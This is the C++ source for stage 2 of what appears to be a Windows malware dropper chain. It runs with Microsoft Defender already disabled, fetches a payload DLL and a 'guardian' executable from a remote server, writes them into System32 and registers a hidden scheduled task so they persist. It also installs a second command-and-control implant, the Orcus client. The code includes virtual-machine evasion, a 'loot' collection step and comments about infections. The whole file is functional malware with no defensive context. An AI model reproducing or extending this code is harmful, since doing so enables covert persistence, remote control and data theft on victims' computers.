#include "../common/rbh_shared.h"
#include "stage2.h"
#include "loot.h"

// stage2_main.cpp — Stage 2 implementation. Runs under an admin token with
// Defender already silenced. Pulls host.exe and payload.dll, validates both
// before the first write, drops them to System32, registers the task, and
// launches the guardian.

// Entry: in the real chain stage 2 is mapped in memory by Stage 1 — the
// context arrives through TakeStageHandoff() from the mapped image's DOS
// header. Direct-run (operator testing) resolves config itself.

namespace {

constexpr DWORD kArtifactRetryDelaysMs[3] = { 5000, 15000, 30000 };

bool PullArtifact(const WCHAR* baseUrl, const WCHAR* path, const WCHAR* key,
                  std::vector<BYTE>& out, SIZE_T maxBytes) {
    for (DWORD attempt = 0; attempt < 3; ++attempt) {
        if (attempt > 0) {
            for (DWORD waited = 0; waited < kArtifactRetryDelaysMs[attempt - 1]; waited += 100) {
                SessionSleep(100);
                if (IsSessionEnding()) return false;
            }
        }

        WCHAR url[512] = {0};
        if (swprintf_s(url, 512, L"%s%s", baseUrl, path) <= 0) return false;
        if (!HttpGet(url, key, out, maxBytes)) {
            SecureZeroMemory(out.data(), out.size());
            out.clear();
            continue;
        }
        return true;
    }
    return false;
}

bool BuildSystem32Path(const WCHAR* name, WCHAR* out, size_t cch) {
    WCHAR systemDir[MAX_PATH_LEN] = {0};
    UINT len = GetSystemDirectoryW(systemDir, MAX_PATH_LEN);
    if (!len || len >= MAX_PATH_LEN) return false;
    return swprintf_s(out, cch, L"%s\\%s", systemDir, name) > 0;
}

// 32-bit images belong in SysWOW64: launched from System32 a WOW64 process
// hits file redirection and the .NET client never starts (bench-proven).
bool BuildWow64Path(const WCHAR* name, WCHAR* out, size_t cch) {
    WCHAR wow64Dir[MAX_PATH_LEN] = {0};
    UINT len = GetSystemWow64DirectoryW(wow64Dir, MAX_PATH_LEN);
    if (!len || len >= MAX_PATH_LEN) return false;
    return swprintf_s(out, cch, L"%s\\%s", wow64Dir, name) > 0;
}

static bool WriteFileAtomic(const WCHAR* target, const std::vector<BYTE>& data) {
    // Per-process temp name: stage 2 can run several times at once, and a
    // shared "<target>.tmp" lets one instance delete another's half-written
    // file - every writer then fails and the install is silently lost.
    WCHAR tmp[MAX_PATH_LEN] = {0};
    if (swprintf_s(tmp, MAX_PATH_LEN, L"%s.%lu.tmp", target,
                   (unsigned long)GetCurrentProcessId()) <= 0) return false;

    DeleteFileW(tmp);
    HANDLE file = CreateFileW(tmp, GENERIC_WRITE, 0, NULL,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return false;

    DWORD written = 0;
    bool ok = WriteFile(file, data.data(), (DWORD)data.size(), &written, NULL) != FALSE &&
              written == data.size();
    CloseHandle(file);
    if (!ok) {
        DeleteFileW(tmp);
        return false;
    }

    // Normal attributes first if replacing an existing file.
    DWORD attrs = GetFileAttributesW(target);
    if (attrs != INVALID_FILE_ATTRIBUTES) {
        SetFileAttributesW(target, FILE_ATTRIBUTE_NORMAL);
    }

    if (!MoveFileExW(tmp, target, MOVEFILE_REPLACE_EXISTING)) {
        DeleteFileW(tmp);
        return false;
    }
    // No hidden/system attrs in System32 — no reason to add them.
    SetFileAttributesW(target, FILE_ATTRIBUTE_NORMAL);
    return true;
}

bool WriteSystem32File(const WCHAR* name, const std::vector<BYTE>& data) {
    WCHAR target[MAX_PATH_LEN] = {0};
    if (!BuildSystem32Path(name, target, MAX_PATH_LEN)) return false;
    return WriteFileAtomic(target, data);
}

bool WriteWow64File(const WCHAR* name, const std::vector<BYTE>& data) {
    WCHAR target[MAX_PATH_LEN] = {0};
    if (!BuildWow64Path(name, target, MAX_PATH_LEN)) return false;
    return WriteFileAtomic(target, data);
}

// The Orcus client targets .NET Framework 3.5 (CLR 2.0). Windows 10/11
// ship 4.x and 3.5 is an optional feature - without it the client dies on
// start with a visible .NET error dialog. Skip the drop entirely then.
bool DotNet35Enabled() {
    WCHAR keyPath[MAX_PATH_LEN] = {0};
    WCHAR valueName[32] = {0};
    StreamDecodeWide(kNet35Key, sizeof(kNet35Key), keyPath, MAX_PATH_LEN);
    StreamDecodeWide(kNet35Install, sizeof(kNet35Install), valueName, 32);
    if (!keyPath[0] || !valueName[0]) return false;

    HKEY key = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, KEY_READ, &key) != ERROR_SUCCESS) {
        return false;
    }
    DWORD install = 0;
    DWORD size = sizeof(install);
    DWORD type = 0;
    LSTATUS status = RegQueryValueExW(key, valueName, NULL, &type,
                                      reinterpret_cast<BYTE*>(&install), &size);
    RegCloseKey(key);
    return status == ERROR_SUCCESS && type == REG_DWORD &&
           size == sizeof(install) && install == 1;
}

// Enables the .NET 3.5 feature through DISM when it is missing - Windows
// 10/11 can pull it from Windows Update and the CLR loads without a reboot.
// Hidden console, bounded wait: a slow or offline box just skips the drop.
bool EnableDotNet35() {
    if (DotNet35Enabled()) return true;

    WCHAR systemDir[MAX_PATH_LEN] = {0};
    WCHAR dismPath[MAX_PATH_LEN] = {0};
    WCHAR args[256] = {0};
    if (!GetSystemDirectoryW(systemDir, MAX_PATH_LEN)) return false;
    if (swprintf_s(dismPath, MAX_PATH_LEN, L"%s\\dism.exe", systemDir) <= 0) return false;
    StreamDecodeWide(kNetFx3Args, sizeof(kNetFx3Args), args, 256);
    if (!args[0]) return false;

    std::wstring commandLine = L"\"" + std::wstring(dismPath) + L"\" " + std::wstring(args);
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(NULL, &commandLine[0], NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &startup, &process)) {
        return false;
    }
    DWORD result = WaitForSingleObject(process.hProcess, 180000);
    SafeCloseHandle(process.hThread);
    SafeCloseHandle(process.hProcess);
    return result == WAIT_OBJECT_0 && DotNet35Enabled();
}

// Side checks stage 2 runs itself after launching as a child process:
// VM gate + exclusion re-verification. Fail closed — no gate, no install.
static void Stage1EntrySideChecks(StageContext* ctx) {
    if (VmDetected()) {
        // Guest machine that somehow reached stage 2 — refuse everything.
        ExitProcess(0);
    }
#if RBH_DEFENDER_SILENCE
    if (!ExclusionVerified()) {
        // Exclusions didn't survive between stage 1 and now — refuse.
        ExitProcess(0);
    }
#endif
    ctx->canInstall = TRUE;
}
}  // namespace

extern "C" void __stdcall Stage2Entry(StageContext* ctx) {
    if (!ctx) return;

    // The elevated child is running: tell the parent its hand-off worked so
    // it can stop retrying (SignalElevationReady in elevate.cpp).
    SignalElevationReady();

    // Locked-down branch: no exclusion, no install. Run the embedded beacon
    // in memory and hold — nothing touches disk.
    if (!ctx->canInstall) {
        // No embedded beacon in this build; the stage binary itself is the
        // memory-only fallback path for a later revision. Exit clean.
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        SecureZeroMemory(ctx->launchToken, sizeof(ctx->launchToken));
        return;
    }

    g_cfg.criticalEnabled = false;
    if (!GetSystemDriveRoot(g_cfg.systemDrive, 4)) return;
    if (!GetVolumeSerial(g_cfg.systemDrive, g_cfg.volumeSerial, 16)) return;
    if (!IsAdmin()) return;  // never persist from a non-admin token

    // Idempotent install: one launch can deliver stage 2 several times in a
    // row (three stage-1 entries observed in a single trace). If the artifacts
    // are already on disk there is nothing left to do.
    {
        WCHAR installedName[64] = {0};
        StreamDecodeWide(kGuardianName, sizeof(kGuardianName), installedName, 64);
        WCHAR installedPath[MAX_PATH_LEN] = {0};
        if (installedName[0] &&
            BuildSystem32Path(installedName, installedPath, MAX_PATH_LEN) &&
            GetFileAttributesW(installedPath) != INVALID_FILE_ATTRIBUTES) {
            SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
            return;
        }
    }

    // Otherwise serialize the duplicates: wait for the instance that is
    // already installing instead of bailing out - if it fails half-way, the
    // next one takes over and finishes the job.
    WCHAR mutexPrefix[128] = {0};
    StreamDecodeWide(kGuardGlobalPrefix, sizeof(kGuardGlobalPrefix), mutexPrefix, 128);
    if (mutexPrefix[0]) {
        WCHAR mutexName[192] = {0};
        if (swprintf_s(mutexName, 192, L"%s%s-s2", mutexPrefix, g_cfg.volumeSerial) > 0) {
            HANDLE once = CreateMutexW(NULL, FALSE, mutexName);
            DWORD waited = once ? WaitForSingleObject(once, 120000) : WAIT_FAILED;
            if (waited != WAIT_OBJECT_0) {
                SafeCloseHandle(once);
                SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
                return;
            }
            // Owned until process exit; the kernel releases it then.
        }
    }

    // stage 2: pull + write + install. The payload DLL goes first so a
    // partial install never leaves an activation binary without its module —
    // the guardian exe is the artifact that implies activation.
    std::vector<BYTE> hostBuf;
    std::vector<BYTE> dllBuf;

    if (!PullArtifact(ctx->baseUrl, ctx->hostPath, ctx->pullKey,
                      hostBuf, RBH_MAX_HOST_BYTES)) {
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!ValidatePe64(hostBuf.data(), hostBuf.size(), false)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    if (!PullArtifact(ctx->baseUrl, ctx->dllPath, ctx->pullKey,
                      dllBuf, RBH_MAX_DLL_BYTES)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!ValidatePe64(dllBuf.data(), dllBuf.size(), true)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    // Both validated — now write.
    WCHAR guardianName[64] = {0};
    WCHAR payloadName[60] = {0};
    StreamDecodeWide(kGuardianName, sizeof(kGuardianName), guardianName, 64);
    StreamDecodeWide(kPayloadName, sizeof(kPayloadName), payloadName, 60);
    if (!guardianName[0] || !payloadName[0]) return;

    // Write the payload DLL first — a partial install must never leave an
    // activation binary without its module. The guardian exe is the
    // artifact that implies the chain is live.
    if (!WriteSystem32File(payloadName, dllBuf)) {
        SecureZeroMemory(hostBuf.data(), hostBuf.size());
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!WriteSystem32File(guardianName, hostBuf)) {
        // Payload written, guardian failed — remove the orphaned DLL.
        SecureZeroMemory(dllBuf.data(), dllBuf.size());
        WCHAR orphan[MAX_PATH_LEN] = {0};
        if (BuildSystem32Path(payloadName, orphan, MAX_PATH_LEN)) DeleteFileW(orphan);
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    SecureZeroMemory(hostBuf.data(), hostBuf.size());
    SecureZeroMemory(dllBuf.data(), dllBuf.size());

    // Scheduled task — hidden, boot+logon, restart policy, guardian path.
    WCHAR guardianPath[MAX_PATH_LEN] = {0};
    if (!BuildSystem32Path(guardianName, guardianPath, MAX_PATH_LEN)) {
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }
    if (!CreateGuardianTask(guardianPath)) {
        // No persistence, no install: drop the guardian so the next run does
        // not mistake a half-install for a finished one.
        DeleteFileW(guardianPath);
        SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
        return;
    }

    // First run through the same path the task uses. Ready event keeps the
    // launch from racing the task registration.
    HANDLE readyEvent = CreateReadyEvent();
    LaunchGuardian(guardianPath, &readyEvent);
    SafeCloseHandle(readyEvent);

    // Orcus client (second C2 implant): pull, validate, drop to System32 and
    // register its logon task. Best-effort by design - the sliver chain is
    // already live at this point, so a missing or bad artifact never rolls
    // anything back.
    if (ctx->orcusPath[0] && EnableDotNet35()) {
        std::vector<BYTE> orcusBuf;
        if (PullArtifact(ctx->baseUrl, ctx->orcusPath, ctx->pullKey,
                         orcusBuf, RBH_MAX_ORCUS_BYTES) &&
            ValidatePeImage(orcusBuf.data(), orcusBuf.size())) {
            WCHAR orcusName[64] = {0};
            StreamDecodeWide(kOrcusClientName, sizeof(kOrcusClientName), orcusName, 64);
            if (orcusName[0] && WriteWow64File(orcusName, orcusBuf)) {
                WCHAR orcusFull[MAX_PATH_LEN] = {0};
                if (!BuildWow64Path(orcusName, orcusFull, MAX_PATH_LEN) ||
                    !CreateOrcusTask(orcusFull)) {
                    // The task is the only thing that ever starts it - a
                    // client without one is dead weight on disk.
                    DeleteFileW(orcusFull);
                } else {
                    // Task covers logon; start it now for this session too.
                    (void)LaunchOrcusClient(orcusFull);
                }
            }
        }
        SecureZeroMemory(orcusBuf.data(), orcusBuf.size());
    }

    // The elevation hand-off is long over - remove its plant from the PATH dir.
    (void)RemoveElevationPlant();

    // One-shot loot collection — per infection, strictly after activation.
    // Every failure inside is silent and non-blocking; the pull key must
    // still be live here, so this runs before the zeroing below.
    (void)RunLootPipe(ctx);

    SecureZeroMemory(ctx->pullKey, sizeof(ctx->pullKey));
    SecureZeroMemory(ctx->launchToken, sizeof(ctx->launchToken));
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    g_cfg.criticalEnabled = false;
    if (!GetSystemDriveRoot(g_cfg.systemDrive, 4)) return 0;
    if (!GetVolumeSerial(g_cfg.systemDrive, g_cfg.volumeSerial, 16)) return 0;

    // Mapped-in path: Stage 1 wrote its StageContext into this image's DOS
    // header before entering us. Non-NULL means we are running from memory.
    StageContext* handed = TakeStageHandoff();
    if (handed) {
        Stage2Entry(handed);
        return 0;
    }

    // Direct-run path (operator testing): resolve everything ourselves.
    StageContext ctx = {};
    BOOL hasTlsPin = FALSE;
    BYTE tlsPin[32] = {0};
    if (!HttpGetGithubConfig(ctx.baseUrl, 256, ctx.pullKey, 128, tlsPin, &hasTlsPin)) {
        StreamDecodeWide(kVpsBaseFallback, sizeof(kVpsBaseFallback), ctx.baseUrl, 256);
        StreamDecodeWide(kPullKeyFallback, sizeof(kPullKeyFallback), ctx.pullKey, 128);
        if (!ctx.baseUrl[0] || !ctx.pullKey[0]) return 0;
    }
    StreamDecodeWide(kLaunchTokenFallback, sizeof(kLaunchTokenFallback), ctx.launchToken, 64);

    Manifest manifest = {};
    if (!HttpGetManifest(ctx.baseUrl, ctx.pullKey, manifest)) {
        SecureZeroMemory(ctx.pullKey, sizeof(ctx.pullKey));
        SecureZeroMemory(ctx.launchToken, sizeof(ctx.launchToken));
        return 0;
    }
    wcsncpy_s(ctx.stage2Path, manifest.stage2Path, _TRUNCATE);
    wcsncpy_s(ctx.hostPath, manifest.hostPath, _TRUNCATE);
    wcsncpy_s(ctx.dllPath, manifest.dllPath, _TRUNCATE);
    wcsncpy_s(ctx.lootPath, manifest.lootPath, _TRUNCATE);
    wcsncpy_s(ctx.lootHelperPath, manifest.lootHelperPath, _TRUNCATE);
    wcsncpy_s(ctx.orcusPath, manifest.orcusPath, _TRUNCATE);
    wcsncpy_s(ctx.buildId, manifest.buildId, _TRUNCATE);
    if (ctx.launchToken[0] == L'\0') {
        wcsncpy_s(ctx.launchToken, manifest.launchToken, _TRUNCATE);
    }

    // Stage 2 was launched by stage 1 only after the exclusion gate passed,
    // and it re-verifies here anyway — the gate is cheap and fail-closed.
    Stage1EntrySideChecks(&ctx);

    Stage2Entry(&ctx);
    return 0;
}
